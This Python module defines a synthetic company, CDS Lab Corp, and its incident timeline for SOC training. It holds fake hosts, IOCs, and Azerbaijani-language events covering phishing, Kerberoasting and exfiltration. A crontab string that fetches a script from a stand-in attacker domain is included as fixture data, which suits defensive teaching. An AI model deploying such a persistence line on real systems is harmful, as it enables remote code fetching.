"""CDS Lab Corp: the one synthetic company behind the cross-track investigations of the SOC expansion tracks.

Every track sees a different slice of the same incident, so what a student finds in one track is useful in another:
Phishing sees the lure, Windows the workstation, Malware Triage the dropped file, Linux the server the attacker moved
to, SIEM all of it together. Joint Investigations (A–C) use the whole story.

Safety: everything here is invented. Internal addresses are private (10.20.0.0/16); external ones come from the
documentation ranges 203.0.113.0/24 and 198.51.100.0/24 (RFC 5737); every domain ends in .example (RFC 2606). The
"malware" is a description, not a program: its hashes are computed from a harmless marker text, so they match no real
file. Nothing here is ever executed or fetched.
"""
from __future__ import annotations

import hashlib
from dataclasses import dataclass

COMPANY = "CDS Lab Corp"
AD_DOMAIN = "CDSLAB"
MAIL_DOMAIN = "cdslab.example"
TIMEZONE = "UTC"
INCIDENT_DATE = "2026-11-18"


@dataclass(frozen=True)
class Person:
    username: str
    name: str
    department: str
    host: str
    email: str


@dataclass(frozen=True)
class Host:
    name: str
    ip: str
    os: str
    role: str


PEOPLE: tuple[Person, ...] = (
    Person("a.karimova", "Aynur Karimova", "Finance", "WS-FIN-07", "a.karimova@cdslab.example"),
    Person("r.aliyev", "Rauf Aliyev", "Finance", "WS-FIN-03", "r.aliyev@cdslab.example"),
    Person("t.mammadov", "Tural Mammadov", "IT Operations", "WS-IT-02", "t.mammadov@cdslab.example"),
    Person("s.huseynli", "Sevda Huseynli", "HR", "WS-HR-04", "s.huseynli@cdslab.example"),
    Person("deploy", "Deployment service account", "IT Operations", "lnx-app-02", "deploy@cdslab.example"),
    Person("svc_backup", "Backup service account", "IT Operations", "lnx-bkp-01", "svc_backup@cdslab.example"),
)

HOSTS: tuple[Host, ...] = (
    Host("DC-01", "10.20.10.10", "Windows Server 2022", "Domain controller, DNS"),
    Host("EXCH-01", "10.20.10.20", "Windows Server 2019", "Mail gateway (relay)"),
    Host("SRV-SQL-01", "10.20.10.50", "Windows Server 2019", "SQL Server and reporting (svc_sql, svc_report)"),
    Host("SRV-FS-01", "10.20.10.40", "Windows Server 2022", "File server (\\\\SRV-FS-01\\Finance, \\\\SRV-FS-01\\HR)"),
    Host("WS-FIN-07", "10.20.30.47", "Windows 11 23H2", "Finance workstation"),
    Host("WS-FIN-03", "10.20.30.43", "Windows 11 23H2", "Finance workstation"),
    Host("WS-FIN-05", "10.20.30.45", "Windows 11 23H2", "Finance workstation (new employee)"),
    Host("WS-IT-02", "10.20.30.62", "Windows 11 23H2", "IT admin workstation"),
    Host("WS-IT-03", "10.20.30.63", "Windows 11 23H2", "IT helpdesk workstation"),
    Host("WS-HR-04", "10.20.30.74", "Windows 11 23H2", "HR workstation"),
    Host("lnx-app-02", "10.20.40.12", "Ubuntu 22.04 LTS", "Internal application server"),
    Host("lnx-bkp-01", "10.20.40.30", "Rocky Linux 9", "Backup server"),
    Host("proxy-01", "10.20.10.30", "Squid on Debian 12", "Web proxy"),
    Host("fw-edge", "10.20.0.1", "Edge firewall", "Perimeter firewall / NAT"),
)

# attacker infrastructure (documentation ranges and .example domains only)
LOOKALIKE_DOMAIN = "cdslab-payroll.example"        # sender domain of the lure
SENDER = "payroll@cdslab-payroll.example"
SENDER_IP = "203.0.113.77"
C2_DOMAIN = "cdn-update-sync.example"
C2_IP = "198.51.100.23"
EXFIL_DOMAIN = "upload-cdn-sync.example"            # the upload host seen in W7 (Sysmon)
EXFIL_IP = "203.0.113.77"
DOWNLOAD_URL = "http://cdn-update-sync.example/s/u.bin"
SSH_SOURCE_INTERNAL = "10.20.30.47"                # the compromised workstation, moving to Linux

# the synthetic "sample": a harmless marker text stands in for file bytes; nothing executable exists
_SAMPLE_MARKER = b"CDS Lab Corp synthetic training sample upd_sync.exe - not a program"
_DOC_MARKER = b"CDS Lab Corp synthetic training sample Invoice_2026_11.docm - not a document"


def _hashes(marker: bytes) -> dict[str, str]:
    return {"md5": hashlib.md5(marker).hexdigest(), "sha1": hashlib.sha1(marker).hexdigest(),
            "sha256": hashlib.sha256(marker).hexdigest()}


ATTACHMENT = {"name": "Invoice_2026_11.docm", "size": 48_213, **_hashes(_DOC_MARKER)}
PAYLOAD = {"name": "upd_sync.exe", "path": r"C:\Users\a.karimova\AppData\Roaming\UpdSync\upd_sync.exe", "size": 162_304,
           **_hashes(_SAMPLE_MARKER)}
SCHEDULED_TASK = r"\UpdSyncTask"
CRON_LINE = "*/10 * * * * curl -s http://cdn-update-sync.example/l.sh -o /tmp/.l.sh"


@dataclass(frozen=True)
class StoryEvent:
    time: str           # UTC, ISO 8601
    track: str          # which track sees it first: phishing | windows | malware | linux | siem
    host: str
    source: str         # the log or artefact where it appears
    what: str           # one line, Azerbaijani
    mitre: str = ""


STORY: tuple[StoryEvent, ...] = (
    StoryEvent("2026-11-18T08:42:10Z", "phishing", "EXCH-01", "Mail gateway",
               f"{SENDER} ünvanından a.karimova-ya \"Noyabr maaş fakturası\" məktubu və {ATTACHMENT['name']} qoşması çatır "
               "(SPF fail, DMARC fail).", "T1566.001"),
    StoryEvent("2026-11-18T08:51:02Z", "windows", "WS-FIN-07", "Security 4688 / Sysmon 1",
               "WINWORD.EXE uşaq proses kimi powershell.exe -EncodedCommand işə salır.", "T1059.001"),
    StoryEvent("2026-11-18T08:51:05Z", "windows", "WS-FIN-07", "PowerShell 4104",
               f"Script block {DOWNLOAD_URL} ünvanından fayl yükləyib upd_sync.exe kimi yazır.", "T1105"),
    StoryEvent("2026-11-18T08:51:06Z", "siem", "proxy-01", "Proxy / Sysmon 22",
               f"{C2_DOMAIN} üçün DNS sorğusu və {C2_IP} ünvanına HTTP GET /s/u.bin.", "T1105"),
    StoryEvent("2026-11-18T08:51:09Z", "malware", "WS-FIN-07", "Sysmon 11",
               f"{PAYLOAD['path']} faylı yaradılır.", "T1105"),
    StoryEvent("2026-11-18T08:53:40Z", "windows", "WS-FIN-07", "Security 4698",
               f"{SCHEDULED_TASK} scheduled task-ı hər logon-da upd_sync.exe-ni işə salmaq üçün yaradılır.", "T1053.005"),
    StoryEvent("2026-11-18T08:55:00Z", "siem", "fw-edge", "Firewall / Sysmon 3",
               f"upd_sync.exe {C2_IP}:443 ünvanına hər ~60 saniyədən bir qoşulur (beaconing).", "T1071.001"),
    StoryEvent("2026-11-18T09:01:40Z", "windows", "WS-FIN-07", "Security 4688",
               "upd_sync.exe cmd.exe ilə domen kəşfiyyatı edir: whoami /all, net user /domain, net group \"Domain Admins\" "
               "/domain, nltest /dclist.", "T1087.002"),
    StoryEvent("2026-11-18T09:02:10Z", "windows", "SRV-FS-01", "Security 4625",
               f"{SSH_SOURCE_INTERNAL} (WS-FIN-07) ünvanından fayl serverinə NTLM ilə password spraying: 7 hesab, hər birinə "
               "bir-iki parol.", "T1110.003"),
    StoryEvent("2026-11-18T09:06:02Z", "windows", "SRV-FS-01", "Security 4624 / 5140",
               "r.aliyev hesabı ilə uğurlu şəbəkə girişi (Logon Type 3, NTLM, mənbə WS-FIN-07) və \\\\*\\Finance paylaşımına giriş.",
               "T1078.002"),
    StoryEvent("2026-11-18T09:12:02Z", "windows", "DC-01", "Security 4771 / 4740",
               "WS-FIN-07-dən Kerberos pre-authentication ilə brute force (Administrator, s.huseynli, t.mammadov, hər birinə 8 "
               "parol): s.huseynli və t.mammadov hesabları bloklanır.", "T1110.001"),
    StoryEvent("2026-11-18T09:18:31Z", "linux", "lnx-app-02", "auth.log (sshd)",
               f"{SSH_SOURCE_INTERNAL} ünvanından deploy hesabına bir neçə uğursuz SSH parolu.", "T1110.001"),
    StoryEvent("2026-11-18T09:20:12Z", "linux", "lnx-app-02", "auth.log (sshd)",
               f"{SSH_SOURCE_INTERNAL} ünvanından deploy hesabı ilə uğurlu SSH girişi.", "T1021.004"),
    StoryEvent("2026-11-18T09:24:55Z", "linux", "lnx-app-02", "auth.log (sudo)",
               "deploy hesabı sudo cəhdi edir: \"user NOT in sudoers\".", ""),
    StoryEvent("2026-11-18T09:31:08Z", "linux", "lnx-app-02", "syslog (cron) / auditd",
               f"deploy-un crontab-ına {C2_DOMAIN} ünvanından skript yükləyən sətir əlavə olunur.", "T1053.003"),
    StoryEvent("2026-11-18T09:36:01Z", "windows", "DC-01", "Security 4769 / 4768",
               "WS-FIN-07-dən r.aliyev adı ilə Kerberoasting (svc_sql, svc_report, svc_backup üçün RC4 servis biletləri), "
               "hesab adlarının yoxlanması və svc_legacy üçün AS-REP roasting.", "T1558.003"),
    StoryEvent("2026-11-18T09:40:00Z", "siem", "SIEM", "Korrelyasiya",
               "Phishing → PowerShell → yükləmə → scheduled task → beaconing → SSH → cron: bir hücum zənciri.", ""),
    StoryEvent("2026-11-18T10:04:11Z", "windows", "WS-FIN-07", "Security 4688",
               "upd_sync.exe \"net use\" ilə SRV-FS-01-in Backup$ paylaşımına svc_backup hesabı ilə qoşulur; parol "
               "command line-da açıq görünür.", "T1021.002"),
    StoryEvent("2026-11-18T10:04:12Z", "windows", "DC-01", "Security 4768 / 4769",
               "Oflayn sındırılmış parolla svc_backup servis hesabı WS-FIN-07-dən Kerberos ilə SRV-FS-01-ə daxil olur.",
               "T1078.002"),
    StoryEvent("2026-11-18T10:07:05Z", "windows", "WS-FIN-07", "PowerShell 4104 / WinRM 6",
               f"upd_sync.exe PowerShell 2.0 cəhdindən sonra 5.1 ilə {C2_DOMAIN}/s/r.ps1 skriptini yaddaşa yükləyir; skript "
               "svc_backup ilə SRV-FS-01-də Finance fayllarını D:\\Backup\\fin_q4.zip-ə arxivləyir.", "T1021.006"),
    StoryEvent("2026-11-18T10:11:52Z", "windows", "WS-FIN-07", "Sysmon 1 / 3 / 22 / 26",
               f"fin_q4.zip q4.bin adı ilə iş stansiyasına kopyalanır və adı msedgeupd.exe-yə dəyişdirilmiş curl.exe ilə "
               f"{EXFIL_DOMAIN} ({EXFIL_IP}) ünvanına göndərilir; fayllar 10:14:50-də silinir.", "T1048.002"),
    StoryEvent("2026-11-18T10:16:20Z", "windows", "WS-FIN-07", "Sysmon 13 / Security 4702",
               "upd_sync.exe özünü OneDriveUpdate.exe adı ilə kopyalayıb HKCU Run açarına əlavə edir, \\UpdSyncTask-ı hər 30 "
               "dəqiqəyə dəyişir; service yaratmaq cəhdi (sc create) access denied ilə bitir.", "T1547.001"),
    StoryEvent("2026-11-18T10:24:10Z", "windows", "SRV-FS-01", "Security 1102 / System 104 / 4719",
               "svc_backup remoting ilə Defender real-time protection-ı söndürür, D:\\Backup\\fin_q4.zip-i silir, Security və "
               "Windows PowerShell loglarını təmizləyir, Process Creation auditini söndürür.", "T1070.001"),
)

IOCS: tuple[tuple[str, str], ...] = (
    ("email", SENDER),
    ("domain", LOOKALIKE_DOMAIN),
    ("ip", SENDER_IP),
    ("domain", C2_DOMAIN),
    ("ip", C2_IP),
    ("domain", EXFIL_DOMAIN),
    ("ip", EXFIL_IP),
    ("url", DOWNLOAD_URL),
    ("file", ATTACHMENT["name"]),
    ("sha256", ATTACHMENT["sha256"]),
    ("file", PAYLOAD["name"]),
    ("sha256", PAYLOAD["sha256"]),
    ("scheduled_task", SCHEDULED_TASK),
)

# Joint Investigations (unlocked when the listed tracks are complete)
JOINT_CASES: tuple[tuple[str, str, tuple[str, ...], str], ...] = (
    ("joint-a", "Joint Investigation A: workstation in the SIEM", ("windows", "siem"), "intermediate"),
    ("joint-b", "Joint Investigation B: from inbox to implant", ("phishing", "windows", "malware"), "advanced"),
    ("joint-c", "Joint Investigation C: the full CDS Lab Corp incident", ("windows", "linux", "siem", "phishing", "malware"),
     "advanced"),
)


def host(name: str) -> Host:
    return next(h for h in HOSTS if h.name == name)


def person(username: str) -> Person:
    return next(p for p in PEOPLE if p.username == username)
